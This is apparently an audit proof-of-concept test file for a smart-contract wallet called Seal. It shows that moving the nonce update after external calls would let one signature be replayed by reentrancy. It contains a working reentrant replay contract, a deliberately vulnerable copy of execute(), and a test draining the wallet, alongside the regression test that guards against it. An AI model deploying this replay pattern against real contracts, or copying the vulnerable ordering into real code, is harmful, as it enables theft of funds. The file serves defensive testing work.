// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

// Claim: "execute-nonce-ordering-unpinned". Seal.execute is safe today because it writes
// `nonce = n + 1` BEFORE running the calls. Nothing in the test suite pins that ordering:
// moving the write after the call loop (mutant S11, a natural "effects after success" refactor)
// still passes all 61 tests in test/. This file shows
//   1. what that refactor would allow: one owner signature paid out again and again by a
//      re-entering call target (test_poc_S11_reentrantReplayDrainsSeal, run against an exact
//      copy of the mutated execute() etched onto the Seal implementation), and
//   2. the missing regression test, which passes on the real code and fails on S11
//      (test_kill_execute_reentrantReplayFails).
//
// Run: forge test --match-path test/poc/execute-nonce-ordering-unpinned.t.sol -vv

import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";
import {VerifierRegistry} from "../../src/seal/VerifierRegistry.sol";

/// A merchant / dapp contract the owner pays. When armed with the owner's signed execute
/// calldata (the relayer has it; so does anyone watching the mempool), its receive() re-submits
/// that same calldata to the paying Seal while it is still being paid.
contract KReenterer {
    address public seal;
    bytes public armed;
    uint256 public hits; // payments received
    uint256 public replays; // nested execute calls that succeeded
    bool public lastReplayOk;
    bytes public lastReplayRet;

    function arm(address seal_, bytes calldata data) external {
        seal = seal_;
        armed = data;
    }

    receive() external payable {
        ++hits;
        if (armed.length == 0 || seal.balance < msg.value) return;
        (bool ok, bytes memory ret) = seal.call(armed);
        lastReplayOk = ok;
        lastReplayRet = ret;
        if (ok) ++replays;
    }
}

/// Mutant S11: the storage layout, immutables and execute()/executeDigest() of src/seal/Seal.sol,
/// with the single change that `nonce = n + 1;` sits after the call loop instead of before it.
/// (Only the execute path is needed: the Seal is created and initialized by the real code first.)
contract SealS11 {
    struct Call {
        address target;
        uint256 value;
        bytes data;
    }

    uint8 public constant FALCON = 1;
    bytes32 internal constant EXECUTE_TAG = keccak256("QB-SEAL-v1:execute");

    VerifierRegistry public immutable registry;
    address public immutable factory;

    bytes32 public keyHash;
    uint8 public backupAlg;
    bytes32 public backupKeyHash;
    uint256 public nonce;
    uint256 public recoveryNonce;
    bytes32 public pendingKeyHash;
    uint64 public recoveryReadyAt;

    event Executed(uint256 indexed nonce, address indexed relayer, uint256 fee);

    error Expired();
    error WrongKey();
    error BadSignature();
    error CallFailed(uint256 index, bytes reason);
    error FeeFailed();

    constructor(VerifierRegistry registry_, address factory_) {
        registry = registry_;
        factory = factory_;
    }

    function execute(
        Call[] calldata calls,
        uint256 deadline,
        uint256 relayerFee,
        bytes calldata publicKey,
        bytes calldata signature
    ) external returns (bytes[] memory results) {
        if (block.timestamp > deadline) revert Expired();
        if (keccak256(publicKey) != keyHash) revert WrongKey();
        uint256 n = nonce;
        bytes32 digest = executeDigest(calls, deadline, relayerFee, n);
        if (!registry.verify(FALCON, publicKey, abi.encodePacked(digest), signature)) revert BadSignature();

        results = new bytes[](calls.length);
        for (uint256 i; i < calls.length; ++i) {
            (bool ok, bytes memory ret) = calls[i].target.call{value: calls[i].value}(calls[i].data);
            if (!ok) revert CallFailed(i, ret);
            results[i] = ret;
        }
        nonce = n + 1; // <-- S11: moved here from before the loop
        if (relayerFee != 0) {
            (bool paid,) = msg.sender.call{value: relayerFee}("");
            if (!paid) revert FeeFailed();
        }
        emit Executed(n, msg.sender, relayerFee);
    }

    function executeDigest(Call[] calldata calls, uint256 deadline, uint256 relayerFee, uint256 nonce_)
        public
        view
        returns (bytes32)
    {
        return keccak256(
            abi.encode(
                EXECUTE_TAG, block.chainid, address(this), nonce_, keccak256(abi.encode(calls)), deadline, relayerFee
            )
        );
    }

    receive() external payable {}
}

contract ExecuteNonceOrderingUnpinnedPoC is Base {
    uint256 constant FUNDS = 5 ether;
    uint256 constant PRICE = 1 ether;

    Seal seal;
    KReenterer merchant;

    function setUp() public override {
        super.setUp();
        seal = _aliceSeal();
        vm.deal(address(seal), FUNDS);
        merchant = new KReenterer();
    }

    /// Alice signs ONE payment of 1 ETH to the merchant; the relayer/merchant arms the merchant
    /// with that exact calldata and submits it.
    function _signAndArm() internal returns (bytes memory txData) {
        Seal.Call[] memory calls = _call(address(merchant), PRICE, "");
        uint256 deadline = vm.getBlockTimestamp() + 1 hours;
        bytes memory sig = _signExec(seal, alicePk, calls, deadline, 0);
        txData = abi.encodeCall(Seal.execute, (calls, deadline, 0, alicePk, sig));
        merchant.arm(address(seal), txData);
    }

    /// Against mutant S11: one signature, five payments. The Seal is drained.
    function test_poc_S11_reentrantReplayDrainsSeal() public {
        // Swap the logic behind every Seal clone for the mutant (same immutables, same layout).
        SealS11 mutant = new SealS11(registry, address(factory));
        vm.etch(factory.implementation(), address(mutant).code);

        bytes memory txData = _signAndArm();
        vm.prank(relayer);
        (bool ok,) = address(seal).call(txData);
        assertTrue(ok, "outer execute succeeds");

        emit log_named_uint("payments Alice signed", 1);
        emit log_named_uint("payments the merchant received", merchant.hits());
        emit log_named_decimal_uint("merchant balance (ETH)", address(merchant).balance, 18);
        emit log_named_decimal_uint("seal balance (ETH)", address(seal).balance, 18);

        assertEq(merchant.hits(), FUNDS / PRICE, "one signature paid out 5 times");
        assertEq(merchant.replays(), FUNDS / PRICE - 1, "4 nested replays of the same signed batch succeeded");
        assertEq(address(merchant).balance, FUNDS, "merchant took everything");
        assertEq(address(seal).balance, 0, "Seal drained");
        assertEq(seal.nonce(), 1, "nonce moved only once");
    }

    /// The missing regression test (kills S11). Passes on the real code: the nested replay fails
    /// with BadSignature because the nonce was already bumped, and Alice pays exactly once.
    function test_kill_execute_reentrantReplayFails() public {
        bytes memory txData = _signAndArm();
        vm.prank(relayer);
        (bool ok,) = address(seal).call(txData);
        assertTrue(ok, "outer execute succeeds");

        assertEq(merchant.hits(), 1, "paid once");
        assertFalse(merchant.lastReplayOk(), "re-entrant replay rejected");
        assertEq(bytes4(merchant.lastReplayRet()), Seal.BadSignature.selector);
        assertEq(address(merchant).balance, PRICE);
        assertEq(address(seal).balance, FUNDS - PRICE);
        assertEq(seal.nonce(), 1);
    }
}
